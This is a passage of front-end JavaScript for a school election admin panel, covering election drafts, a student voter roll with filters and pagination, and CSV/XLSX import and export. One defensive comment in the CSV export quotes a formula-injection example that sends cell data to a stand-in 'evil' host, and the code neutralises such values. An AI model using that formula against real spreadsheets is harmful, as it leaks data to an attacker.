                    <div>${wizardMode === 'edit' && wizardDraft.status === 'draft' ? `<button class="btn btn-secondary" onclick="saveDraftElection()">Save draft</button>` : ''}<button class="btn btn-primary" onclick="finalizeElection()">${wizardMode === 'setup' ? 'Add to election day' : 'Save election changes'}</button></div>
                </div>
            </div>
        </div>
    `;
}

// Shows validation/save errors as a toast instead of a static banner
// pinned to the top of a (often long) form — a fixed banner up there
// gets scrolled out of view once the admin is deep into a multi-position
// candidate form, whereas a toast is always visible regardless of scroll
// position, and already follows dark/light mode like the rest of the UI.
// Field-level errors are still shown inline next to the specific input
// (see wizardInvalidFields above) — this is just the summary.
function showWizardError(msg){
    showToast(msg, 'error', { duration: 7000 });
}
// No-op now that errors show as a toast rather than a persistent banner —
// kept so existing call sites (e.g. saveDraftElection) don't need to change.
function clearWizardError(){}

function handlePhotoUpload(evt, posIdx, candIdx){
    const file = evt.target.files[0];
    if (!file) return;
    const reader = new FileReader();
    reader.onload = e => {
        wizardDraft.positions[posIdx].candidates[candIdx].photo = e.target.result;
        const img = document.getElementById(`preview_${posIdx}_${candIdx}`);
        if (img) { img.src = e.target.result; img.style.opacity = 1; }
    };
    reader.readAsDataURL(file);
}

function buildElectionPayload(isDraftSave){
    return {
        csrf_token: CSRF_TOKEN,
        id: wizardDraft.id,
        type: wizardDraft.type,
        department: wizardDraft.department,
        name: wizardDraft.name,
        results_visibility: wizardDraft.resultsVisibility,
        parties_enabled: wizardDraft.partiesEnabled,
        parties: wizardDraft.parties,
        is_draft_save: !!isDraftSave,
        positions: wizardDraft.positions.map(p => ({
            title: p.title,
            winner_count: p.winner_count || 1,
            candidate_limit: p.candidate_limit || null,
            year_restriction: p.year_restriction || null,
            candidates: p.candidates.map(c => ({
                name: c.name,
                photo: c.photo,
                candidate_year: c.candidate_year,
                department: c.department,
                platform: c.platform,
                party: c.party,
            }))
        }))
    };
}

async function submitElection(payload, {isDraft} = {}){
    try {
        const res = await fetch(ELECTIONS_API, {
            method: 'PUT',
            headers: {'Content-Type': 'application/json'},
            body: JSON.stringify(payload)
        });
        const result = await res.json();
        if (res.ok && result.success) {
            const syLabel = wizardDraft.targetSchoolYearLabel || '';
            const syNote = syLabel ? ` (school year ${syLabel})` : '';
            addLog(`${isDraft ? 'Saved draft' : 'Updated'} election: ${wizardDraft.name || '(untitled)'}${syNote}`);
            showToast(`${isDraft ? 'Draft saved' : 'Election updated'}${syNote}.`, 'success');
            wizardDraft = null;
            wizardOriginalSnapshot = null;
            wizardMode = 'edit';
            document.getElementById('electionWizardView').style.display = 'none';
            document.getElementById('electionListView').style.display = 'block';
            await loadElectionList();
        } else {
            showWizardError(result.error || 'Something went wrong.');
        }
    } catch (e) {
        showWizardError('Network error. Please try again.');
    }
}

async function finalizeElection(){
    wizardInvalidFields = new Set();
    const messages = [];
    if (wizardMode === 'edit' && wizardDraft.type === 'DSG' && wizardDraft.department) {
        wizardDraft.positions.forEach(pos => {
            if (pos.candidates) {
                pos.candidates.forEach(cand => { cand.department = wizardDraft.department; });
            }
        });
    }
    wizardDraft.positions.forEach((p, i) => {
        p.candidates.forEach((c, j) => {
            if (!c.name.trim()) {
                wizardInvalidFields.add(`cand_name_${i}_${j}`);
                messages.push(`Candidate ${j+1} in position "${p.title}" is missing a name.`);
            }
            if (!c.department) {
                wizardInvalidFields.add(`cand_department_${i}_${j}`);
                messages.push(`Candidate ${j+1} in position "${p.title}" needs a faculty.`);
            }
        });
    });
    if (messages.length) {
        renderWizard();
        showWizardError(messages.length === 1 ? messages[0] : `Please fix ${messages.length} issues: ${messages.join(' ')}`);
        return;
    }

    if (wizardMode === 'setup') {
        const key = setupEditingKey || organizationKey(wizardDraft.type, wizardDraft.department);
        electionSetupDraft.elections[key] = JSON.parse(JSON.stringify(wizardDraft));
        wizardDraft = null;
        wizardOriginalSnapshot = null;
        setupEditingKey = null;
        document.getElementById('electionWizardView').style.display = 'none';
        document.getElementById('electionSetupView').style.display = 'block';
        renderElectionSetup();
        showToast('Ballot added to election day setup.', 'success');
        return;
    }

    if (!wizardDraft.id) {
        showWizardError('Use New election to create ballots inside an election day.');
        return;
    }
    await submitElection(buildElectionPayload(false));
}

async function saveDraftElection(){
    if (wizardMode !== 'edit' || !wizardDraft.id || wizardDraft.status !== 'draft') {
        showWizardError('New ballots are kept in election day setup until you start the day.');
        return;
    }
    clearWizardError();
    if (!wizardDraft.name || !wizardDraft.name.trim()) {
        showWizardError('Give the election a name before saving it as a draft.');
        return;
    }
    if (!wizardDraft.type) {
        showWizardError('Choose an election type before saving it as a draft.');
        return;
    }
    await submitElection(buildElectionPayload(true), {isDraft: true});
}

// (saveSchedule, startElection, pauseElection, endElection, deleteElection,
// and viewElectionResults are defined earlier, right after renderElectionList.)

// ------------------------------------------------------------------
// STUDENTS PANEL (already uses API)
// ------------------------------------------------------------------
let studentFilters = { search:'', department:'', program:'', schoolYear:'', year:'', account:'' };
let studentDraft = null;
let allStudentsCache = null;   // cached student list — avoids refetching on every keystroke/filter change
let studentPage = 1;
const STUDENTS_PER_PAGE = 15;
let lastFilteredStudents = []; // the filtered (but not yet paginated) list from the most recent render, used by CSV export

// Fetches the student list once and reuses it until something invalidates
// it (a create/edit/delete, or an explicit force refresh when the panel is
// opened). Typing in the search box or changing a filter dropdown just
// re-filters this cached array instead of hitting the API again.
async function fetchStudents(force = false){
    if (!force && allStudentsCache) return allStudentsCache;
    const res = await fetch(STUDENTS_API);
    allStudentsCache = await res.json();
    return allStudentsCache;
}

// Builds a CSV file from an array of student objects (as returned by the
// API) and triggers a browser download. Escapes quotes/commas per RFC 4180.
// Shared by every CSV download in this file (student export, the import
// template, and results export) so the blob/escaping logic lives in one
// place instead of being copy-pasted per feature.
function downloadCSV(filename, headers, rows){
    // RFC 4180 quoting alone does NOT stop spreadsheet formula
    // evaluation: an imported roster value such as
    // =HYPERLINK("http://evil/"&A1) gets that cell written verbatim
    // into the export, and it runs when an admin opens it in
    // Excel. Prefix formula-trigger characters with a quote.
    const csvEscape = v => {
        let s = String(v ?? '');
        if (/^[=+\-@\t\r]/.test(s)) s = "'" + s;
        return `"${s.replace(/"/g, '""')}"`;
    };
    const csv = [headers, ...rows].map(r => r.map(csvEscape).join(',')).join('\r\n');
    const blob = new Blob([csv], {type: 'text/csv;charset=utf-8;'});
    const url = URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url;
    a.download = filename;
    document.body.appendChild(a);
    a.click();
    a.remove();
    URL.revokeObjectURL(url);
}

// Admin-set lifecycle flag (see users.account_status / migration_schoolyear.sql).
// Distinct from registration_status (whether the ACCOUNT can log in) —
// this is about whether year progression should auto-advance normally or
// needs manual handling at the next school-year rollover.
const ACCOUNT_STATUS_LABEL = {
    normal: 'Normal',
    repeating: 'Repeating',
    undergrad_repeating: 'Undergrad (Repeating)',
    suspended_repeating: 'Suspended (Repeating)',
    dropped: 'Dropped',
    graduated: 'Graduated',
};

const MAX_IMPORT_ROWS = 2000;
const MAX_IMPORT_BYTES = 5 * 1024 * 1024;
const STUDENT_IMPORT_HEADERS = ['Student ID', 'Full Name', 'Faculty', 'Program', 'School Year Started', 'Year Level', 'Email', 'Lifecycle Status'];
const STUDENT_IMPORT_FIELDS = {
    studentid: 'student_id', id: 'student_id', studentno: 'student_id',
    fullname: 'fullName', name: 'fullName', studentname: 'fullName',
    faculty: 'department', department: 'department', facultycode: 'department', departmentcode: 'department',
    program: 'programId', programname: 'programId', programid: 'programId',
    schoolyearstarted: 'schoolYearId', schoolyear: 'schoolYearId', schoolyearid: 'schoolYearId', yearstarted: 'schoolYearId',
    yearlevel: 'yearLevel', currentyearlevel: 'yearLevel',
    email: 'email', emailaddress: 'email',
    lifecyclestatus: 'accountStatus', accountstatus: 'accountStatus', lifecycle: 'accountStatus',
};
let studentImportBusy = false;

function parseStudentCSV(text){
    const rows = [];
    let row = [];
    let field = '';
    let quoted = false;
    text = String(text || '').replace(/^\uFEFF/, '');
    for (let i = 0; i < text.length; i++) {
        const char = text[i];
        if (char === '"') {
            if (quoted && text[i + 1] === '"') {
                field += '"';
                i++;
            } else {
                quoted = !quoted;
            }
        } else if (char === ',' && !quoted) {
            row.push(field);
            field = '';
        } else if ((char === '\n' || char === '\r') && !quoted) {
            if (char === '\r' && text[i + 1] === '\n') i++;
            row.push(field);
            rows.push(row);
            row = [];
            field = '';
        } else {
            field += char;
        }
    }
    if (field !== '' || row.length) {
        row.push(field);
        rows.push(row);
    }
    return rows;
}

function normalizeStudentImportValue(value){
    return String(value ?? '').trim().toLowerCase().replace(/[^a-z0-9]/g, '');
}

function studentImportRowsFromMatrix(matrix){
    if (!Array.isArray(matrix) || !matrix.length) throw new Error('The spreadsheet is empty.');
    const fields = matrix[0].map(normalizeStudentImportValue).map(header => STUDENT_IMPORT_FIELDS[header] || '');
    if (!['student_id', 'fullName', 'department', 'programId', 'schoolYearId'].every(field => fields.includes(field))) {
        throw new Error('Use the Template headers so Student ID, name, faculty, program, and school year can be matched.');
    }
    const dataRows = matrix.slice(1);
    while (dataRows.length && dataRows[dataRows.length - 1].every(cell => String(cell ?? '').trim() === '')) dataRows.pop();
    if (dataRows.length > MAX_IMPORT_ROWS) throw new Error(`A spreadsheet may contain at most ${MAX_IMPORT_ROWS.toLocaleString()} student rows.`);

    return dataRows.map(cells => {
        const source = Array.isArray(cells) ? cells : [];
        const raw = {};
        fields.forEach((field, index) => {
            if (field && !Object.prototype.hasOwnProperty.call(raw, field)) raw[field] = source[index] ?? '';
        });
        const faculty = (settingsData.departments || []).find(d =>
            normalizeStudentImportValue(d.code) === normalizeStudentImportValue(raw.department)
            || normalizeStudentImportValue(d.name) === normalizeStudentImportValue(raw.department)
        );
        const rawProgram = String(raw.programId ?? '').trim();
        const program = (settingsData.programs || []).find(p =>
            p.department_id === faculty?.id && (
                String(p.id) === rawProgram || normalizeStudentImportValue(p.name) === normalizeStudentImportValue(rawProgram)
            )
        );
        const rawSchoolYear = String(raw.schoolYearId ?? '').trim();
        const schoolYear = (settingsData.school_years || []).find(sy =>
            String(sy.id) === rawSchoolYear || normalizeStudentImportValue(sy.label) === normalizeStudentImportValue(rawSchoolYear)
        );
        const yearLevel = (settingsData.year_levels || []).find(y => normalizeStudentImportValue(y.name) === normalizeStudentImportValue(raw.yearLevel));
        const lifecycle = Object.entries(ACCOUNT_STATUS_LABEL).find(([key, label]) =>
            normalizeStudentImportValue(key) === normalizeStudentImportValue(raw.accountStatus)
            || normalizeStudentImportValue(label) === normalizeStudentImportValue(raw.accountStatus)
        );
        return {
            student_id: String(raw.student_id ?? '').trim(),
            fullName: String(raw.fullName ?? '').trim(),
            department: faculty?.code || String(raw.department ?? '').trim(),
            programId: program ? program.id : rawProgram,
            schoolYearId: schoolYear ? schoolYear.id : rawSchoolYear,
            yearLevel: yearLevel ? yearLevel.name : String(raw.yearLevel ?? '').trim(),
            email: String(raw.email ?? '').trim(),
            accountStatus: lifecycle ? lifecycle[0] : (String(raw.accountStatus ?? '').trim() || 'normal'),
        };
    });
}

function downloadStudentImportTemplate(){
    const faculty = settingsData.departments?.[0];
    const program = (settingsData.programs || []).find(p => p.department_id === faculty?.id);
    const schoolYear = activeSchoolYear || schoolYearOptions?.[0];
    downloadCSV('student_import_template.csv', STUDENT_IMPORT_HEADERS, [[
        'REPLACE_WITH_ID', 'Replace with official full name', faculty?.code || '',
        program?.name || '', schoolYear?.label || '', yearOptions?.[0] || '', '', 'normal',
    ]]);
    showToast('Template downloaded. Replace the sample row before importing.', 'info');
}

function openStudentImport(){
    if (studentImportBusy) return;
    document.getElementById('studentImportFile')?.click();
}

async function readStudentSpreadsheet(file){
    if (file.size > MAX_IMPORT_BYTES) throw new Error('Choose a CSV or XLSX file no larger than 5 MB.');
    const extension = file.name.split('.').pop()?.toLowerCase();
    if (extension === 'csv') return parseStudentCSV(await file.text());
    if (extension !== 'xlsx') throw new Error('Only CSV and XLSX files are supported.');
    if (typeof XLSX === 'undefined') throw new Error('The spreadsheet reader is still loading. Check your connection and try again.');
    const workbook = XLSX.read(await file.arrayBuffer(), {type: 'array'});
    const sheetName = workbook.SheetNames?.[0];
    if (!sheetName) throw new Error('The workbook has no worksheets.');
    return XLSX.utils.sheet_to_json(workbook.Sheets[sheetName], {header: 1, defval: '', raw: false});
}

function showStudentImportReport(result){
    const skipped = Array.isArray(result.skipped) ? result.skipped : [];
    const returnFocus = document.activeElement;
    const overlay = document.createElement('div');
    overlay.className = 'modal-overlay';
    const close = () => {
        overlay.remove();
        document.removeEventListener('keydown', onKeydown);
        const importButton = document.querySelector('[data-student-import]');
        if (importButton?.isConnected) importButton.focus();
        else returnFocus?.focus?.();
    };
    const onKeydown = event => { if (event.key === 'Escape') close(); };
    document.addEventListener('keydown', onKeydown);
    overlay.innerHTML = `
        <div class="modal-box" role="dialog" aria-modal="true" aria-labelledby="studentImportReportTitle" style="max-width:720px;max-height:82vh;overflow:auto;">
            <h2 id="studentImportReportTitle">Student import complete</h2>
            <p class="muted"><strong>${Number(result.imported) || 0}</strong> added to the voter roll. <strong>${skipped.length}</strong> skipped. Existing records were not changed.</p>
            ${skipped.length ? `<h3>Skipped rows</h3><ol class="import-skipped-list">${skipped.map(item => `<li>Row ${Number(item.row) || 0} · ${escapeHtml(item.student_id || 'No Student ID')} — ${escapeHtml(item.error)}</li>`).join('')}</ol>` : '<p class="muted">Every row was imported successfully.</p>'}
            <button type="button" class="btn btn-primary">Done</button>
        </div>`;
    overlay.addEventListener('click', event => { if (event.target === overlay) close(); });
    document.body.appendChild(overlay);
    overlay.querySelector('button')?.addEventListener('click', close);
    overlay.querySelector('button')?.focus();
}

async function importStudentSpreadsheet(file){
    if (!file || studentImportBusy) return;
    const importButton = document.querySelector('[data-student-import]');
    studentImportBusy = true;
    document.querySelectorAll('[data-student-import]').forEach(button => { button.disabled = true; });
    try {
        const matrix = await readStudentSpreadsheet(file);
        const rows = studentImportRowsFromMatrix(matrix);
        if (!rows.length) throw new Error('The spreadsheet has no student rows.');
        const confirmed = await showConfirmModal({
            title: 'Import this voter roster?',
            message: `${rows.length.toLocaleString()} row${rows.length === 1 ? '' : 's'} ready to review. Invalid rows and Student IDs already in the system will be skipped; existing records will never be overwritten.`,
            confirmLabel: 'Import students',
            danger: false,
            returnFocus: importButton,
        });
        if (!confirmed) return;
        const response = await fetch(STUDENTS_API, {
            method: 'POST',
            headers: {'Content-Type': 'application/json'},
            body: JSON.stringify({csrf_token: CSRF_TOKEN, bulkImport: true, rows})
        });
        const result = await response.json();
        if (!response.ok || result.error) throw new Error(result.error || 'The import could not be completed.');
        showStudentImportReport(result);
        addLog(`Imported ${result.imported} student records; skipped ${result.skipped_count || 0}.`);
        showToast(`${result.imported} student record${result.imported === 1 ? '' : 's'} imported.`, 'success');
        allStudentsCache = null;
        await renderStudentList(true);
    } catch (error) {
        showToast(error.message || 'Could not read the spreadsheet.', 'error', {duration: 7000});
    } finally {
        studentImportBusy = false;
        document.querySelectorAll('[data-student-import]').forEach(button => { button.disabled = false; });
        if (document.getElementById('panel-students')?.classList.contains('active') && !document.querySelector('.modal-overlay')) {
            document.querySelector('[data-student-import]')?.focus();
        }
    }
}

function exportStudentsCSV(students){
    if (!students.length) { showToast('Nothing to export for the current filters.', 'warning'); return; }
    const statusLabelMap = {active:'Active', suspended:'Suspended', unregistered:'Unregistered'};
    const headers = ['Student ID','Full Name','Email','Program','Faculty','School Year','Year Level','Access','Lifecycle'];
    const rows = students.map(s => [
        s.student_id, s.name, s.email || '', s.program || '', s.department || '', s.school_year_label || '', s.year_level || '',
        statusLabelMap[s.status] || s.status, ACCOUNT_STATUS_LABEL[s.account_status] || s.account_status || 'Normal'
    ]);
    downloadCSV(`students_${new Date().toISOString().slice(0,10)}.csv`, headers, rows);
    showToast(`Exported ${students.length} student${students.length === 1 ? '' : 's'} to CSV.`, 'success');
}

function blankStudentDraft(){
    return {
        id: null, studentId: '', fullName: '', department: '', programId: null, schoolYearId: (activeSchoolYear || {}).id || null,
        yearLevel: (computeYearLevelClient((activeSchoolYear || {}).start_year).label || ''), email: '', status: 'unregistered', accountStatus: 'normal',
        password: '',
    };
}

// A student who can actually cast a ballot right now: an active account
// that hasn't been marked dropped or graduated. This is the same
// definition results.php and electionTurnout() use, so every "out of N"
// denominator in the app agrees.
function isEligibleVoter(student){
    return student.status === 'active'
        && student.account_status !== 'dropped'
        && student.account_status !== 'graduated';
}

// Which elections is this student actually eligible for? SSG is open to
// everyone; a DSG election only applies to students in that department.
// Draft elections aren't visible to students yet, and archived elections
// are past cycles — neither counts toward anyone's current "X of Y voted"
// total. This mirrors the student dashboard's own election filter.
function eligibleElectionsForStudent(student){
    return currentElections.filter(e =>
        e.status !== 'draft' && e.status !== 'archived'
        && (e.type === 'SSG' || e.department === student.department)
    );
}

// Returns {votedCount, totalCount, label, cssClass} for the "All Elections"
// view, or {eligible, voted, label, cssClass} for a single selected election.
function voteStatusForStudent(student, electionFilter){
    if (electionFilter) {
        const election = currentElections.find(e => String(e.id) === String(electionFilter));
        const eligible = election
            && election.status !== 'draft'
            && election.status !== 'archived'
            && (election.type === 'SSG' || election.department === student.department);
        if (!eligible) return { eligible: false, voted: false, label: 'N/A', cssClass: 'unregistered' };
        const voted = (student.voted_election_ids || []).some(vid => String(vid) === String(election.id));
        return { eligible: true, voted, label: voted ? '✔ Voted' : 'Not Voted', cssClass: voted ? 'voted' : 'not-voted' };
    }
    const eligible = eligibleElectionsForStudent(student);
    const votedCount = eligible.filter(e => (student.voted_election_ids || []).some(vid => String(vid) === String(e.id))).length;
    if (eligible.length === 0) return { votedCount: 0, totalCount: 0, label: 'No elections yet', cssClass: 'unregistered' };
    const cssClass = votedCount === eligible.length ? 'voted' : (votedCount === 0 ? 'not-voted' : 'active');
    return { votedCount, totalCount: eligible.length, label: `${votedCount}/${eligible.length} voted`, cssClass };
}

async function renderStudentList(forceRefresh = false){
    // Skeleton placeholder while the (possibly cached) fetch resolves —
    // only shows real loading skeleton on a hard refresh, since a cached
    // re-filter resolves near-instantly and a flash would be worse than
    // nothing.
    if (forceRefresh || !allStudentsCache) {
        document.getElementById('panel-students').innerHTML = `
            <div class="roster-summary">${'<div class="skeleton skel-stat-box"></div>'.repeat(4)}</div>
            <div class="skeleton skel-card" style="height:80px;"></div>
            <div class="skeleton skel-card" style="height:380px;"></div>
        `;
    }
    try {
        const students = await fetchStudents(forceRefresh);
        const total = students.length;

        const eligibleStudents = students.filter(isEligibleVoter);
        const voted = eligibleStudents.filter(s => voteStatusForStudent(s, '').votedCount > 0).length;
        const notVoted = Math.max(eligibleStudents.length - voted, 0);
        const turnoutPct = eligibleStudents.length ? Math.round((voted / eligibleStudents.length) * 100) : 0;
        const activeAccounts = students.filter(s => s.status === 'active').length;
        const eligiblePct = total ? Math.round((eligibleStudents.length / total) * 100) : null;
        const pendingPct = eligibleStudents.length ? Math.round((notVoted / eligibleStudents.length) * 100) : null;
        const activePct = total ? Math.round((activeAccounts / total) * 100) : null;
        const inactiveAccounts = total - activeAccounts;

        const selectedFaculty = (settingsData.departments || []).find(d => d.code === studentFilters.department);
        const programFilterOptions = (settingsData.programs || []).filter(p => !studentFilters.department || (selectedFaculty && String(p.department_id) === String(selectedFaculty.id)));

        const filtered = students.filter(s => {
            if (studentFilters.search) {
                const q = studentFilters.search.toLowerCase();
                if (!s.name.toLowerCase().includes(q) && !s.student_id.toLowerCase().includes(q) && !(s.program || '').toLowerCase().includes(q)) return false;
            }
            if (studentFilters.department && s.department !== studentFilters.department) return false;
            if (studentFilters.program && String(s.program_id) !== String(studentFilters.program)) return false;
            if (studentFilters.schoolYear && String(s.school_year_id) !== String(studentFilters.schoolYear)) return false;
            if (studentFilters.year && s.year_level !== studentFilters.year) return false;
            if (studentFilters.account && s.status !== studentFilters.account) return false;
            return true;
        }).sort((a,b) => a.name.localeCompare(b.name));
        lastFilteredStudents = filtered;

        // Paginate — keeps the DOM small even with a few thousand students.
        const totalPages = Math.max(1, Math.ceil(filtered.length / STUDENTS_PER_PAGE));
        if (studentPage > totalPages) studentPage = totalPages;
        if (studentPage < 1) studentPage = 1;
        const pageStart = (studentPage - 1) * STUDENTS_PER_PAGE;
        const pageItems = filtered.slice(pageStart, pageStart + STUDENTS_PER_PAGE);

        const statusLabelMap = {active:'Active', suspended:'Suspended', unregistered:'Unregistered'};

        const rows = pageItems.map(s => `
            <tr>
                <td data-label="Student ID" class="student-nowrap" title="${escapeHtml(s.student_id)}">${escapeHtml(s.student_id)}</td>
                <td data-label="Student" class="name-cell" title="${escapeHtml(s.name)}${s.email ? ' - ' + escapeHtml(s.email) : ''}"><span class="name-cell-text"><span class="nm">${escapeHtml(s.name)}</span>${s.email ? `<div class="sub">${escapeHtml(s.email)}</div>` : ''}</span></td>
                <td data-label="Program" title="${escapeHtml(s.program || 'Not assigned')}">${escapeHtml(s.program || 'Not assigned')}</td>
                <td data-label="Faculty" title="${escapeHtml(s.department)}">${escapeHtml(s.department)}</td>
                <td data-label="School year started" class="student-nowrap" title="${escapeHtml(s.school_year_label || '-')}">${escapeHtml(s.school_year_label || '-')}</td>
                <td data-label="Year level" class="student-nowrap">${escapeHtml(s.year_level || '-')}</td>
                <td data-label="Access Status" title="${escapeHtml(statusLabelMap[s.status] || s.status)}">${escapeHtml(statusLabelMap[s.status] || s.status)}</td>
                <td data-label="Student Status" title="${(s.account_status && s.account_status !== 'normal') ? escapeHtml(ACCOUNT_STATUS_LABEL[s.account_status] || s.account_status) : 'Normal'}">${(s.account_status && s.account_status !== 'normal') ? escapeHtml(ACCOUNT_STATUS_LABEL[s.account_status] || s.account_status) : 'Normal'}</td>
                <td data-label="Actions" class="student-actions">
                    <div class="row-actions">
                        <button class="btn btn-primary btn-sm" title="Edit student record" onclick="editStudent(${s.id})">Edit</button>
                    </div>
                </td>
            </tr>
        `).join('');

        const anyFilterActive = !!(studentFilters.search || studentFilters.department || studentFilters.program || studentFilters.schoolYear || studentFilters.year || studentFilters.account);

        // A completely empty roster (first-run, no filters) gets a proper
        // "get started" prompt instead of a bare "no matches" table row.
        const emptyState = total === 0
            ? `<tr class="empty-row"><td colspan="9">
                    <div class="empty-state"><span class="empty-code">00</span><h3>The voter roll is empty</h3><p>Add the first student to establish enrollment and voting eligibility.</p><button class="btn btn-primary btn-sm" onclick="openRegisterStudent()">Register a student</button></div>
               </td></tr>`
            : `<tr class="empty-row"><td colspan="9"><div class="empty-state compact"><h3>No matching records</h3><p>Try a different name, ID, faculty, program, school year started, year level, or access status.</p><button class="btn btn-secondary btn-sm" onclick="studentFilters={search:'',department:'',program:'',schoolYear:'',year:'',account:''};studentPage=1;renderStudentList();">Clear all filters</button></div></td></tr>`;

        // Clickable page numbers - every page when few, a windowed
        // "1 ... p-1 p p+1 ... n" when many; arrows stay at both ends.
        const pageNums = [];
        if (totalPages <= 7) {
            for (let n = 1; n <= totalPages; n++) pageNums.push(n);
        } else {
            pageNums.push(1);
            const from = Math.max(2, studentPage - 1);
            const to = Math.min(totalPages - 1, studentPage + 1);
            if (from > 2) pageNums.push('…');
            for (let n = from; n <= to; n++) pageNums.push(n);
            if (to < totalPages - 1) pageNums.push('…');
            pageNums.push(totalPages);
        }
        const pageButtons = pageNums.map(n => n === '…'
            ? '<span class="page-gap">…</span>'
            : `<button class="page-btn ${n === studentPage ? 'current' : ''}" onclick="goToStudentPage(${n})" ${n === studentPage ? 'aria-current="page"' : ''}>${n}</button>`).join('');

        // The bar stays visible whenever there is anything to page through,
        // even on a single page (arrows/page 1 disabled there) - the admin
        // should always see where records sit, not discover pagination only
        // after the roster crosses a threshold.
        const paginationBar = filtered.length > 0 ? `
            <div class="pagination-bar">
                <span class="page-info">Showing ${pageStart + 1}-${Math.min(pageStart + STUDENTS_PER_PAGE, filtered.length)} of ${filtered.length}</span>
                <div class="page-controls">
                    <button onclick="goToStudentPage(1)" ${studentPage<=1?'disabled':''} title="First page">&laquo;</button>
                    <button onclick="goToStudentPage(studentPage-1)" ${studentPage<=1?'disabled':''} title="Previous page">&lsaquo;</button>
                    ${pageButtons}
                    <button onclick="goToStudentPage(studentPage+1)" ${studentPage>=totalPages?'disabled':''} title="Next page">&rsaquo;</button>
                    <button onclick="goToStudentPage(${totalPages})" ${studentPage>=totalPages?'disabled':''} title="Last page">&raquo;</button>
                </div>
            </div>` : '';
        // Typing in the search box re-renders the whole panel on every
        // keystroke; without restoring focus + caret the input is destroyed
        // mid-word ("Aet" became "A" and dropped the admin back to the page).
        const searchEl = document.getElementById('stuSearch');
        const searchFocused = document.activeElement === searchEl;
        const searchCaret = searchFocused ? searchEl.selectionStart : null;

        document.getElementById('panel-students').innerHTML = `
            <div id="studentListView">
                <section class="roster-summary" aria-label="Voter roll summary">
                    ${metricCard({label:'Eligible voters', value:eligibleStudents.length, detail:`${eligibleStudents.length} of ${total} enrolled students · ${eligiblePct ?? 0}% eligible`, percent:eligiblePct, ratioLabel:'Eligible'})}
                    ${metricCard({label:'Ballots recorded', value:voted, detail:`${voted} of ${eligibleStudents.length} eligible voters · ${turnoutPct}% turnout`, percent:eligibleStudents.length ? turnoutPct : null, ratioLabel:'Submitted'})}
                    ${metricCard({label:'Awaiting a ballot', value:notVoted, detail:`Eligible voters without a ballot · ${pendingPct ?? 0}% still pending`, percent:pendingPct, ratioLabel:'Pending'})}
                    ${metricCard({label:'Active accounts', value:activeAccounts, detail:`Approved to sign in · ${inactiveAccounts} ${inactiveAccounts === 1 ? 'account' : 'accounts'} not active`, percent:activePct, ratioLabel:'Active'})}
                </section>
                <div class="register-heading compact">
                    <div><h2>Voter roll</h2><p>Check eligibility, find a student, and maintain account access without exposing individual ballot activity.</p></div>
                    <div class="register-actions">
                        <button class="btn btn-secondary" onclick="downloadStudentImportTemplate()">Template</button>
                        <button class="btn btn-secondary" data-student-import onclick="openStudentImport()">Import students</button>
                        <button class="btn btn-secondary" onclick="exportStudentsCSV(lastFilteredStudents)" title="Export the currently filtered list to CSV">Export roster</button>
                        <button class="btn btn-primary" onclick="openRegisterStudent()">Register student</button>
                    </div>
                </div>
                <div class="roster-tools">
                    <div class="roster-filter-grid">
                        <label class="filter-field roster-search roster-filter-search"><span>Search</span><input type="search" id="stuSearch" name="student-filter-query" autocomplete="off" data-form-type="other" placeholder="Search name or student ID" value="${escapeHtml(studentFilters.search)}" oninput="studentFilters.search=this.value; studentPage=1; renderStudentList();"></label>
                        <label class="filter-field roster-filter-faculty"><span>Faculty</span><select aria-label="Filter by faculty" onchange="studentFilters.department=this.value; studentFilters.program=''; studentPage=1; renderStudentList();"><option value="">All faculties</option>${departmentOptions.map(d => { const v = escapeHtml(d); return `<option value="${v}" ${studentFilters.department===d?'selected':''}>${v}</option>`; }).join('')}</select></label>
                        <label class="filter-field roster-filter-program"><span>Program</span><select aria-label="Filter by program" onchange="studentFilters.program=this.value; studentPage=1; renderStudentList();"><option value="">All programs</option>${programFilterOptions.map(p => { const id = escapeHtml(String(p.id)); return `<option value="${id}" ${String(studentFilters.program)===String(p.id)?'selected':''}>${escapeHtml(p.name)}</option>`; }).join('')}</select></label>
                        <label class="filter-field roster-filter-school-year"><span>School year started</span><select aria-label="Filter by school year started" onchange="studentFilters.schoolYear=this.value; studentPage=1; renderStudentList();"><option value="">All school years</option>${schoolYearOptions.map(y => { const id = escapeHtml(String(y.id)); return `<option value="${id}" ${String(studentFilters.schoolYear)===String(y.id)?'selected':''}>${escapeHtml(y.label)}</option>`; }).join('')}</select></label>
                        <label class="filter-field roster-filter-year"><span>Year level</span><select aria-label="Filter by year level" onchange="studentFilters.year=this.value; studentPage=1; renderStudentList();"><option value="">All years</option>${yearOptions.map(y => { const v = escapeHtml(y); return `<option value="${v}" ${studentFilters.year===y?'selected':''}>${v}</option>`; }).join('')}</select></label>
                        <label class="filter-field roster-filter-access"><span>Access Status</span><select aria-label="Filter by access status" onchange="studentFilters.account=this.value; studentPage=1; renderStudentList();"><option value="">All access statuses</option><option value="active" ${studentFilters.account==='active'?'selected':''}>Active</option><option value="unregistered" ${studentFilters.account==='unregistered'?'selected':''}>Unregistered</option><option value="suspended" ${studentFilters.account==='suspended'?'selected':''}>Suspended</option></select></label>
                    </div>
                    <div class="roster-tools-meta"><span>${filtered.length} matching ${filtered.length === 1 ? 'record' : 'records'}</span>${anyFilterActive ? `<button type="button" class="btn btn-ghost btn-sm" onclick="studentFilters={search:'',department:'',program:'',schoolYear:'',year:'',account:''};studentPage=1;renderStudentList();">Reset filters</button>` : ''}</div>
                </div>
                <div class="students-table-wrap">
                    <table class="students-table">
                        <thead><tr><th scope="col">Student ID</th><th scope="col">Student</th><th scope="col">Program</th><th scope="col">Faculty</th><th scope="col">School year started</th><th scope="col">Year level</th><th scope="col">Access Status</th><th scope="col">Student Status</th><th scope="col" class="student-actions">Actions</th></tr></thead>
                        <tbody>${rows || emptyState}</tbody>
                    </table>
                    ${paginationBar}
                </div>
            </div>
            <div id="studentFormView" style="display:none;"></div>
            <input type="file" id="studentImportFile" accept=".csv,.xlsx" hidden onchange="const file=this.files[0];this.value='';if(file)importStudentSpreadsheet(file);">
        `;
        if (searchFocused) {
            const restored = document.getElementById('stuSearch');
            restored.focus();
            restored.setSelectionRange(searchCaret, searchCaret);
        }
    } catch (e) {
        document.getElementById('panel-students').innerHTML = '<div class="alert alert-error">Could not load students.</div>';
    }
}

function goToStudentPage(page){
    studentPage = page;
    renderStudentList();
}

function openRegisterStudent(){
    studentDraft = blankStudentDraft();
    document.getElementById('studentListView').style.display = 'none';
    document.getElementById('studentFormView').style.display = 'block';
    renderStudentForm();
}

async function editStudent(id){
    const students = await fetchStudents();
    const s = students.find(s => String(s.id) === String(id));
    if (!s) return;
    studentDraft = {
        id: s.id,
        studentId: s.student_id,
